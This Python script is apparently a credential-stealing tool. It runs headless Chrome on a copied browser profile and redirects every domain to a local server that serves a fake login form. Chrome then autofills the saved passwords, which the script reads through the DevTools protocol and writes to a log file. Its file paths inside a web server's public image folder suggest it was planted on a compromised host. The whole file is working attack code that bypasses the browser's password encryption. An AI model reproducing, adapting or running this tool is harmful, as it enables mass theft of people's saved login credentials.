#!/usr/bin/env python3
# Browser-self-decrypt driver: local origin server + CDP autofill extraction (MCH host)
import sys, os, json, socket, base64, struct, time, urllib.request, urllib.parse, threading, subprocess
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

BASE = r'C:\laragon\www\mch\public\images\passengers\_x'
UD = os.path.join(BASE, 'ud2')
SRV_PORT = 8765
CDP_PORT = 9223
LOG = os.path.join(BASE, 'run.log')
RES = os.path.join(BASE, 'autofill_out.jsonl')
CHROME = r'C:\Program Files\Google\Chrome\Application\chrome.exe'

FORM = b"""<!doctype html><html><head><meta charset="utf-8"><title>Sign in</title></head><body>
<h2>Sign in</h2>
<form method="post" action="/login" id="f">
<input type="text" name="username" id="username" autocomplete="username">
<input type="password" name="password" id="password" autocomplete="current-password">
<button type="submit">Sign in</button>
</form></body></html>"""

def log(*a):
    try:
        with open(LOG, 'a', encoding='utf-8') as f:
            f.write('%s %s\n' % (time.strftime('%H:%M:%S'), ' '.join(str(x) for x in a)))
    except Exception:
        pass

class H(BaseHTTPRequestHandler):
    protocol_version = 'HTTP/1.0'
    def _send(self, code, body, ctype='text/html'):
        try:
            self.send_response(code)
            self.send_header('Content-Type', ctype)
            self.send_header('Content-Length', str(len(body)))
            self.send_header('Cache-Control', 'no-store')
            self.end_headers()
            self.wfile.write(body)
        except Exception:
            pass
    def do_GET(self):
        host = self.headers.get('Host', '')
        if self.path == '/favicon.ico':
            return self._send(204, b'')
        log('GET', host, self.path)
        self._send(200, FORM)
    def do_POST(self):
        try:
            n = int(self.headers.get('Content-Length') or 0)
        except Exception:
            n = 0
        body = self.rfile.read(n) if n else b''
        log('POST', self.headers.get('Host', ''), self.path, body[:400].decode('latin1'))
        self._send(200, b'ok')
    def log_message(self, *a):
        pass

def serve():
    srv = ThreadingHTTPServer(('127.0.0.1', SRV_PORT), H)
    srv.daemon_threads = True
    srv.serve_forever()

class WS:
    def __init__(self, url, timeout=25):
        assert url.startswith('ws://'), url
        rest = url[5:]
        hostport, _, path = rest.partition('/')
        host, _, port = hostport.partition(':')
        self.s = socket.create_connection((host, int(port or 80)), timeout=timeout)
        self.s.settimeout(timeout)
        key = base64.b64encode(os.urandom(16)).decode()
        self.s.sendall(("GET /%s HTTP/1.1\r\nHost: %s\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: %s\r\nSec-WebSocket-Version: 13\r\n\r\n" % (path, hostport, key)).encode())
        buf = b''
        while b'\r\n\r\n' not in buf:
            c = self.s.recv(4096)
            if not c:
                raise ConnectionError('closed during handshake')
            buf += c
        head, _, self.buf = buf.partition(b'\r\n\r\n')
        if b'101' not in head.split(b'\r\n')[0]:
            raise ConnectionError('handshake failed: ' + head[:200].decode('latin1'))
        self.id = 0
        self.events = []
    def send(self, obj):
        data = json.dumps(obj).encode()
        n = len(data)
        h = bytearray([0x81])
        mask = os.urandom(4)
        if n < 126:
            h.append(0x80 | n)
        elif n < 65536:
            h.append(0x80 | 126); h += struct.pack('>H', n)
        else:
            h.append(0x80 | 127); h += struct.pack('>Q', n)
        h += mask
        self.s.sendall(bytes(h) + bytes(c ^ mask[i % 4] for i, c in enumerate(data)))
    def _exact(self, n):
        while len(self.buf) < n:
            c = self.s.recv(65536)
            if not c:
                raise ConnectionError('closed')
            self.buf += c
        o, self.buf = self.buf[:n], self.buf[n:]
        return o
    def recv(self, timeout=25):
        self.s.settimeout(timeout)
        b1, b2 = self._exact(2)
        op = b1 & 0x0f
        masked = b2 & 0x80
        n = b2 & 0x7f
        if n == 126:
            n = struct.unpack('>H', self._exact(2))[0]
        elif n == 127:
            n = struct.unpack('>Q', self._exact(8))[0]
        mk = self._exact(4) if masked else None
        d = self._exact(n)
        if mk:
            d = bytes(c ^ mk[i % 4] for i, c in enumerate(d))
        if op == 8:
            raise ConnectionError('ws close')
        if op == 9:
            return self.recv(timeout)
        return d.decode('utf-8', 'replace')
    def call(self, method, params=None, timeout=25):
        self.id += 1
        myid = self.id
        self.send({'id': myid, 'method': method, 'params': params or {}})
        t0 = time.time()
        while time.time() - t0 < timeout:
            m = json.loads(self.recv(timeout=timeout))
            if m.get('id') == myid:
                return m
            self.events.append(m)
        raise TimeoutError('cdp ' + method)
    def wait_event(self, name, timeout=20):
        for i, e in enumerate(self.events):
            if e.get('method') == name:
                return self.events.pop(i)
        t0 = time.time()
        while time.time() - t0 < timeout:
            m = json.loads(self.recv(timeout=timeout))
            if m.get('method') == name:
                return m
            self.events.append(m)
        return None

def http(url, method='GET', timeout=8):
    req = urllib.request.Request(url, method=method)
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.read().decode('utf-8', 'replace')

def cdp_alive():
    try:
        http('http://127.0.0.1:%d/json/version' % CDP_PORT, timeout=2)
        return True
    except Exception:
        return False

def launch():
    args = [CHROME, '--headless=new', '--user-data-dir=' + UD,
            '--remote-debugging-port=%d' % CDP_PORT, '--remote-allow-origins=*',
            '--no-first-run', '--no-default-browser-check', '--disable-gpu',
            '--disable-dev-shm-usage', '--disable-background-networking',
            '--disable-component-update', '--disable-sync', '--no-pings',
            '--host-resolver-rules=MAP * 127.0.0.1:%d' % SRV_PORT,
            '--ignore-certificate-errors',
            '--disable-features=HttpsUpgrades,HttpsFirstBalancedModeAutoEnable']
    flags = 0x00000008 | 0x00000200  # DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP
    p = subprocess.Popen(args, close_fds=True, creationflags=flags,
                         stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    log('launched chrome pid=%d' % p.pid)

def browser_ws():
    return json.loads(http('http://127.0.0.1:%d/json/version' % CDP_PORT))['webSocketDebuggerUrl']

def new_target(url='about:blank'):
    u = 'http://127.0.0.1:%d/json/new?%s' % (CDP_PORT, urllib.parse.quote(url, safe=''))
    try:
        return json.loads(http(u, method='PUT'))
    except Exception:
        return json.loads(http(u, method='GET'))

def close_target(tid):
    try:
        http('http://127.0.0.1:%d/json/close/%s' % (CDP_PORT, tid), timeout=3)
    except Exception:
        pass

JS_READ = """(()=>{const u=document.getElementById('username'),p=document.getElementById('password');
return JSON.stringify({u:u?u.value:null,p:p?p.value:null,n:document.querySelectorAll('input').length,
body:(document.body?document.body.innerText.slice(0,150):''),url:location.href});})()"""

def js_val(r):
    res = r.get('result', {}).get('result', {})
    return res.get('value')

def read_vals(ws):
    r = ws.call('Runtime.evaluate', {'expression': JS_READ, 'returnByValue': True}, timeout=10)
    v = js_val(r)
    try:
        return json.loads(v) if v else {}
    except Exception:
        return {'raw': str(v)[:300]}

def interact(ws):
    try:
        r = ws.call('Runtime.evaluate', {'expression': "(()=>{const e=document.getElementById('username');if(!e)return null;e.focus();const q=e.getBoundingClientRect();return JSON.stringify({x:q.x+q.width/2,y:q.y+q.height/2})})()", 'returnByValue': True}, timeout=10)
        v = js_val(r)
        if v:
            c = json.loads(v)
            x, y = c['x'], c['y']
            for typ in ('mousePressed', 'mouseReleased'):
                ws.call('Input.dispatchMouseEvent', {'type': typ, 'x': x, 'y': y, 'button': 'left', 'clickCount': 1}, timeout=8)
            time.sleep(0.3)
            ws.call('Input.dispatchKeyEvent', {'type': 'keyDown', 'key': 'ArrowDown', 'windowsVirtualKeyCode': 40, 'nativeVirtualKeyCode': 40}, timeout=8)
            ws.call('Input.dispatchKeyEvent', {'type': 'keyUp', 'key': 'ArrowDown', 'windowsVirtualKeyCode': 40, 'nativeVirtualKeyCode': 40}, timeout=8)
            time.sleep(0.2)
            ws.call('Input.dispatchKeyEvent', {'type': 'keyDown', 'key': 'Enter', 'windowsVirtualKeyCode': 13, 'nativeVirtualKeyCode': 13}, timeout=8)
            ws.call('Input.dispatchKeyEvent', {'type': 'keyUp', 'key': 'Enter', 'windowsVirtualKeyCode': 13, 'nativeVirtualKeyCode': 13}, timeout=8)
    except Exception as e:
        log('interact err', e)

def probe_one(idx, m):
    t = new_target('about:blank')
    ws = WS(t['webSocketDebuggerUrl'])
    rec = {'i': idx, 'host': m['host'], 'orig': m['orig_url'], 'user_expected': m['username']}
    try:
        try: ws.call('Page.enable', timeout=8)
        except Exception: pass
        try: ws.call('Runtime.enable', timeout=8)
        except Exception: pass
        ws.call('Page.navigate', {'url': m['url']}, timeout=15)
        ws.wait_event('Page.loadEventFired', timeout=10)
        time.sleep(1.5)
        v = read_vals(ws)
        rec.update(v)
        if not rec.get('p'):
            interact(ws)
            time.sleep(0.6)
            v2 = read_vals(ws)
            rec['after'] = v2
            if v2.get('p'):
                rec['p'] = v2.get('p')
                rec['u'] = v2.get('u')
    finally:
        try: ws.s.close()
        except Exception: pass
        close_target(t.get('id', ''))
    return rec

def main():
    start = int(sys.argv[1]) if len(sys.argv) > 1 else 0
    count = int(sys.argv[2]) if len(sys.argv) > 2 else 1
    manifest = json.load(open(os.path.join(BASE, 'manifest.json'), encoding='utf-8'))
    log('=== start', start, 'count', count)
    threading.Thread(target=serve, daemon=True).start()
    time.sleep(0.3)
    if not cdp_alive():
        launch()
    ok = False
    for i in range(80):
        if cdp_alive():
            ok = True
            break
        time.sleep(0.5)
    log('cdp alive', ok)
    if not ok:
        log('ABORT no cdp')
        return
    for idx in range(start, min(start + count, len(manifest))):
        m = manifest[idx]
        try:
            rec = probe_one(idx, m)
        except Exception as e:
            rec = {'i': idx, 'host': m['host'], 'orig': m['orig_url'], 'user_expected': m['username'],
                   'err': '%s: %s' % (type(e).__name__, e)}
        rec['ts'] = time.strftime('%H:%M:%S')
        with open(RES, 'a', encoding='utf-8') as f:
            f.write(json.dumps(rec, ensure_ascii=False) + '\n')
        log('RES', idx, m['host'], 'u=', rec.get('u'), 'p=', (rec.get('p') or '')[:24], 'err=', rec.get('err', ''))
    log('=== done')

if __name__ == '__main__':
    main()
